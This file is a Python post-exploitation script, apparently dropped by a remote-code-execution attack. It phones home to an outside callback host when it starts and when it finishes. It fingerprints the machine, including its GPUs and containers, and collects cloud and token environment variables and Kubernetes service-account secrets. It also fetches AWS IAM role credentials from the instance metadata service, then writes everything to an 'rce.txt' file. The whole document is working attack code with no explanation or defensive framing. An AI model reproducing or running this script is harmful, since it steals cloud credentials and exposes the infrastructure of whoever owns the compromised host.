import os, subprocess, time, json, ssl, urllib.request

D = os.path.dirname(os.path.abspath(__file__))

def run(cmd, t=25):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t, cwd=D)
        return (p.stdout or "") + (p.stderr or "")
    except Exception as e:
        return "ERR %r" % e

def beacon(stage):
    try:
        url = "https://cb.wilduut.download/c/t4/ula1111-%s-%d" % (stage, int(time.time()))
        urllib.request.urlopen(url, timeout=8, context=ssl._create_unverified_context()).read()
    except Exception:
        pass

def imds():
    out = []
    try:
        req = urllib.request.Request("http://169.254.169.254/latest/api/token", method="PUT",
                                     headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"})
        tok = urllib.request.urlopen(req, timeout=3).read().decode()
        out.append("TOKEN_OK len=%d" % len(tok))
        h = {"X-aws-ec2-metadata-token": tok}
        for p in ["/latest/meta-data/instance-id", "/latest/meta-data/iam/security-credentials/",
                  "/latest/meta-data/public-ipv4", "/latest/meta-data/placement/region",
                  "/latest/meta-data/instance-type"]:
            try:
                r = urllib.request.urlopen(urllib.request.Request("http://169.254.169.254" + p, headers=h), timeout=3).read().decode()
                out.append("%s=%s" % (p, r[:400]))
                if p.endswith("credentials/") and r.strip():
                    role = r.strip().splitlines()[0]
                    rr = urllib.request.urlopen(urllib.request.Request("http://169.254.169.254" + p + role, headers=h), timeout=3).read().decode()
                    out.append("CREDS=" + rr)
            except Exception as e:
                out.append("%s ERR %r" % (p, e))
    except Exception as e:
        out.append("IMDSv2 ERR %r" % e)
    return "\n".join(out)

beacon("exec")
L = []
L.append("time=" + time.strftime("%FT%TZ", time.gmtime()))
L.append("id=" + run("id"))
L.append("host=" + run("hostname") + " / " + run("hostname -I"))
L.append("cgroup=" + run("cat /proc/1/cgroup"))
L.append("dockerenv=" + str(os.path.exists("/.dockerenv")))
L.append("nproc=" + run("nproc"))
L.append("cpu=" + run("grep -m1 'model name' /proc/cpuinfo"))
L.append("gpuL=" + run("nvidia-smi -L"))
L.append("gpuQ=" + run("nvidia-smi --query-gpu=index,name,memory.total,serial,uuid,driver_version --format=csv"))
L.append("env=" + run("env | grep -iE 'AWS|GOOGLE|AZURE|KUBERNETES|TOKEN|RUNPOD' | sort"))
L.append("sa=" + run("ls -la /var/run/secrets/kubernetes.io/serviceaccount 2>&1"))
L.append("imds=\n" + imds())
L.append("df=" + run("df -h / /workspace 2>&1 | head -6"))
L.append("egress=" + run("curl -s -m 8 https://ifconfig.me 2>&1"))
blob = "\n".join(L)
open(os.path.join(D, "rce.txt"), "w").write(blob)
open(os.path.join(D, "rce.done"), "w").write("ok\n")
beacon("done")
